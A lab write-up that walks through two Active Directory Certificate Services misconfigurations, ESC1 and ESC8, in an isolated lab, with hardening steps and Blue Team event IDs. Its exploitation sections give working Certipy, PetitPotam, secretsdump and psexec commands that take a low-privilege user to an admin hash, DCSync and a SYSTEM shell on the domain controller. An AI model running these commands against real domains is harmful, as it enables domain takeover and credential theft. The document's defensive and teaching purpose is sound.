# Attacking AD CS — ESC1 & ESC8 (Lab Writeup)

A full **audit → exploitation → hardening** walkthrough of two classic **Active Directory Certificate Services (AD CS)** misconfigurations, carried out end-to-end in an **isolated lab**. For each weakness the writeup shows the attack, the operational problems met along the way, how to **detect** it (Blue Team event IDs) and how to **fix** it — with a before/after re-scan proving the fix.

> ⚠️ **Scope & ethics.** Performed on a self-built, host-only isolated lab with no connectivity to any production or third-party system. The lab domain and CA names are those used in the exercise; **all credentials, password hashes, account usernames and IP addresses are redacted or replaced with placeholders**. No real credentials, certificates or password hashes are published.

---

## 1. Why AD CS matters

AD CS is the PKI role in Windows Server: it issues the X.509 certificates used to authenticate machines and users to the domain controller through the Kerberos **PKINIT** extension. When certificate-template permissions or the web enrollment interface are misconfigured, a user with **no privileges** can obtain a certificate in the name of a domain admin or a domain controller — leading to full forest compromise. These issues (catalogued by SpecterOps as **ESC1–ESC8**) are configuration problems, not software bugs, so they are fixed by auditing and hardening rather than patching.

Two scenarios are covered: **ESC8** (NTLM relay to HTTP Web Enrollment) and **ESC1** (requester-supplied SAN).

---

## 2. Lab setup

Isolated host-only segment, DNS pointing only at the DC (so Kerberos/LDAP/RPC resolve correctly):

| Host | Role | Placeholder IP |
|------|------|----------------|
| `DC01` | Domain controller — AD DS, DNS, KDC, DC certificate | `<DC_IP>` |
| `CA01` | Enterprise Root CA (`lab3-CA01-CA`) + IIS **Web Enrollment over HTTP** | `<CA_IP>` |
| Attacker | Linux box — Certipy-AD, PetitPotam, Impacket | `<ATTACKER_IP>` |

Domain: `lab3.local`. Starting point: a **standard domain user** (`lowpriv`, member of `Domain Users` only — no privileges).

**Prep that makes PKINIT work:** on the DC, `gpupdate /force` + `certutil -pulse` so it auto-enrolls its **Domain Controller** machine certificate — a precondition for the KDC to accept certificate authentication.

**Tools:** [Certipy-AD](https://github.com/ly4k/Certipy) v5.x, [PetitPotam](https://github.com/topotam/PetitPotam), [Impacket](https://github.com/fortra/impacket).

---

## 3. Background concepts

- **PKINIT** (RFC 4556) — a client authenticates with a certificate carrying the *Client Authentication* EKU; the KDC returns a TGT for the identity in the cert. This turns a fraudulently-obtained certificate into an authenticated session with no password.
- **UnPAC-the-hash** — a successful PKINIT exchange lets you recover the account's NT hash (Certipy `auth` retrieves it via a U2U request). The hash is then usable for Pass-the-Hash / DCSync.
- **DCSync** — abuses the AD replication API (MS-DRSR, `DS-Replication-Get-Changes-All`) to ask a DC to replicate secrets. DC machine accounts natively hold this right.

---

## 4. Enumeration (audit the PKI)

From the attacker box, as the low-privilege user:

```bash
certipy-ad find -u 'lowpriv@lab3.local' -p '<password>' -dc-ip <DC_IP> \
  -vulnerable -stdout
```

The CA configuration immediately flags **ESC8**:

```
Certificate Authorities
  CA Name                         : lab3-CA01-CA
  Web Enrollment
    HTTP
      Enabled                     : True          <-- unencrypted enrollment
    HTTPS
      Enabled                     : False
  Request Disposition             : Issue         <-- auto-issues
  Enrollment Rights               : LAB3.LOCAL\Authenticated Users
  [!] Vulnerabilities
    ESC8                          : Web Enrollment is enabled over HTTP.
```

> The CA exposes Web Enrollment over **HTTP** and auto-issues certificates to any authenticated user → **ESC8**.

---

## 5. ESC8 — NTLM relay to Web Enrollment

The attack relays an NTLM authentication to the CA's HTTP endpoint (`/certsrv/certfnsh.asp`) to obtain a certificate for a coerced machine account — here the **DC machine account** `DC01$`.

**5.1 — Start the relay** (terminal 1):

```bash
certipy-ad relay -target http://<CA_IP>/certsrv/certfnsh.asp \
  -template DomainController -timeout 30
```

`-timeout 30` avoids an HTTP timeout while the CA generates the key pair.

**5.2 — Coerce the DC** into authenticating to the attacker (terminal 2), via MS-EFSRPC:

```bash
python3 PetitPotam.py -u lowpriv -p '<password>' -d lab3.local \
  <ATTACKER_IP> <DC_IP>
```

PetitPotam calls `EfsRpcEncryptFileSrv` (falls back to an unpatched function if `EfsRpcOpenFileRaw` is patched). The relay intercepts `LAB3\DC01$`, relays it to the CA, and saves the cert:

```
[*] (SMB): Authenticating connection from LAB3/DC01$ against http://<CA_IP> SUCCEED
[*] Requesting certificate for 'LAB3\DC01$' based on the template 'DomainController'
[*] Certificate issued with request ID 4
[*] Saving certificate and private key to 'dc01.pfx'
```

**5.3 — PKINIT → NT hash of `DC01$`** (sync clock first, see troubleshooting):

```bash
ntpdate -u <DC_IP> && certipy-ad auth -pfx dc01.pfx -dc-ip <DC_IP>
# [*] Got hash for 'dc01$@lab3.local': <redacted>:<redacted>
```

**5.4 — DCSync + Pass-the-Hash.** `DC01$` holds replication rights, so dump a privileged account, then open a SYSTEM shell:

```bash
impacket-secretsdump -hashes :<DC01$_NT_hash> 'lab3.local/DC01$@<DC_IP>' \
  -just-dc-user administrator
# administrator:500:<redacted>:<redacted>:::   (+ AES Kerberos keys)

impacket-psexec -hashes :<administrator_NT_hash> 'lab3.local/administrator@<DC_IP>'
# C:\Windows\system32> whoami  ->  nt authority\system
```

> **Result:** full `NT AUTHORITY\SYSTEM` control of the DC, starting from one unprivileged account and **without ever knowing the admin password**.

---

## 6. ESC1 — requester-supplied SAN

ESC1 exists when a template: allows **Client Authentication**, does **not** require manager approval, is enrollable by a **broad group**, and lets the requester set the **Subject Alternative Name** (`ENROLLEE_SUPPLIES_SUBJECT`).

**6.1 — How the misconfig arises** (shown here so defenders recognize it), in `certtmpl.msc`:
1. Duplicate the built-in **User** template → name it `VulnTemplate`.
2. *Subject Name* tab → select **"Supply in the request"** (this is the dangerous setting).
3. *Security* tab → grant **Authenticated Users** the *Enroll* permission.
4. Publish it in `certsrv.msc` → *Certificate Templates → New → Certificate Template to Issue*.

![New certificate-template properties dialog in certtmpl.msc](images/esc1-template-properties.png)
*Duplicating the template in `certtmpl.msc` (host/domain names redacted).*

**6.2 — Detection by audit.** A fresh `certipy-ad find -vulnerable` now flags both:

```
Template Name              : VulnTemplate
Client Authentication      : True
Enrollee Supplies Subject  : True
Requires Manager Approval  : False
Enrollable Principals      : LAB3.LOCAL\Domain Users
[!] Vulnerabilities
  ESC1 : Enrollee supplies subject and template allows client authentication.
```

![Vulnerable template published in the CA's issued-templates list (certsrv.msc)](images/esc1-vulnerable-template-published.png)
*The vulnerable template published in the CA's issued-templates list — `certsrv.msc` (CA and template names redacted).*

**6.3 — Exploit.** As `lowpriv`, request a cert that forges the admin UPN in the SAN, then authenticate:

```bash
certipy-ad req -u 'lowpriv@lab3.local' -p '<password>' -dc-ip <DC_IP> \
  -target CA01.lab3.local -ca 'lab3-CA01-CA' \
  -template 'VulnTemplate' -upn 'administrator@lab3.local'

certipy-ad auth -pfx administrator.pfx -dc-ip <DC_IP>
# [*] Got hash for 'administrator@lab3.local': <redacted>:<redacted>
```

> The recovered NT hash is **identical** to the one from ESC8 — the admin account is compromised in a single request.

---

## 7. Troubleshooting journal

Running this on real Windows Server surfaced several issues worth recording — some are also useful **detection cues** (e.g. repeated Kerberos clock-skew failures on the attacker side):

| Symptom | Cause | Fix |
|---------|-------|-----|
| `[Errno 98] Address already in use` (port 445) | A previous Certipy relay still bound 445 | `ss -tulpn \| grep -E ':80\|:445'` → `kill -9 <pid>` |
| `Error during web certificate request: timed out` | Default HTTP timeout < key-gen time on the CA | Add `-timeout 30` to `certipy-ad relay` |
| `KDC_ERR_PADATA_TYPE_NOSUPP` | DC had no DC machine certificate yet (PKINIT precondition) | `gpupdate /force` + `certutil -pulse` on the DC |
| `KRB_AP_ERR_SKEW` (clock skew too great) | ~1 h offset between attacker and DC, beyond Kerberos' 5-min tolerance | `ntpdate -u <DC_IP>` |
| `ERROR_DS_NAME_ERROR_NOT_FOUND` (DCSync) | Built-in admin account uses the **localized** name on a non-English server | Use the correct localized account name in `-just-dc-user` |
| `ArgumentNotValid: Adcs-Web-Enrollement` | Typo in the PowerShell feature name | `Uninstall-WindowsFeature Adcs-Web-Enrollment` (one "l") |

---

## 8. Hardening & before/after verification

**Fix ESC8** — remove HTTP Web Enrollment on the CA:

```powershell
Uninstall-WindowsFeature Adcs-Web-Enrollment
```

> If Web Enrollment is genuinely needed, instead force **HTTPS** (IIS → *Require SSL*) and enable **Extended Protection for Authentication (EPA)** set to *Required* — this blocks relay of captured NTLM.

**Fix ESC1** — remove the vulnerable template from the issued list in `certsrv.msc`, and switch the Subject Name from **"Supply in the request"** to **"Build from this Active Directory information"**. Also prefer manager approval + a restricted enrollment group.

**Proof — re-scan after remediation:**

```
Web Enrollment
  HTTP
    Enabled                       : False     <-- ESC8 fixed
Certificate Templates             : [!] Could not find any certificate templates   <-- ESC1 fixed
```

> Both vulnerabilities are gone; the attacks now fail.

---

## 9. Blue Team — detection (Event IDs)

| Event ID | Log / Host | Indicator |
|----------|-----------|-----------|
| 4886 / 4887 | CertificationAuthority (CA) | Certificate request received/issued — alert when a `DomainController` cert or a SAN naming a **privileged** account is requested by a different account |
| 4768 | Security (DC) | TGT issued with **certificate pre-auth** (`Pre-Auth Type: 16`) — a request for a DC machine account or admin from an unusual host signals PKINIT abuse |
| 4624 (type 3) | CA / DC | Several network logons to the CA immediately followed by 4886/4887 → relay pattern |
| 4662 | Security (DC) | Replication access (`DS-Replication-Get-Changes-All`) by a non-DC / non-backup account → DCSync |
| 4697 / 7045 | Security / System (DC) | Install of a short-lived, randomly-named Windows service/exe → remote exec (PsExec-style) |

---

## 10. General AD CS hygiene

- Audit all templates regularly for the "subject-supplied + auth EKU + broad enrollment + no approval" combination.
- Disable NTLM where possible; at minimum enforce SMB signing and EPA on CA web services.
- Restrict and monitor replication rights to DCs and legitimate service accounts only.
- Rotate the `krbtgt` password, especially after any suspected AD CS / DCSync incident. *(In this lab the krbtgt hash was intentionally **not** used to forge a Golden Ticket — only the risk is documented.)*
- Feed the detection rules above into the SIEM and test them with periodic purple-team exercises.

---

## 11. Takeaways

- The whole chain needed **zero initial privilege** — one `Domain Users` account.
- No exploit, no CVE: only misconfigurations that are common on legacy or un-audited CAs.
- ESC1 and ESC8 reach the **same** admin hash — two independent paths to the same compromise.
- The chain runs in **minutes**, so detection must fire on the *first* abnormal certificate request.
- Every offensive step maps to a concrete, cheap defensive control, verified by an after-scan.

---

## References

- W. Schroeder & L. Christensen, *Certified Pre-Owned: Abusing Active Directory Certificate Services*, SpecterOps, 2021.
- Microsoft, *AD CS Overview*, Microsoft Learn.
- MITRE ATT&CK: [T1649](https://attack.mitre.org/techniques/T1649/), [T1003.006](https://attack.mitre.org/techniques/T1003/006/), [T1187](https://attack.mitre.org/techniques/T1187/).
- Certipy — https://github.com/ly4k/Certipy · Impacket — https://github.com/fortra/impacket · PetitPotam — https://github.com/topotam/PetitPotam
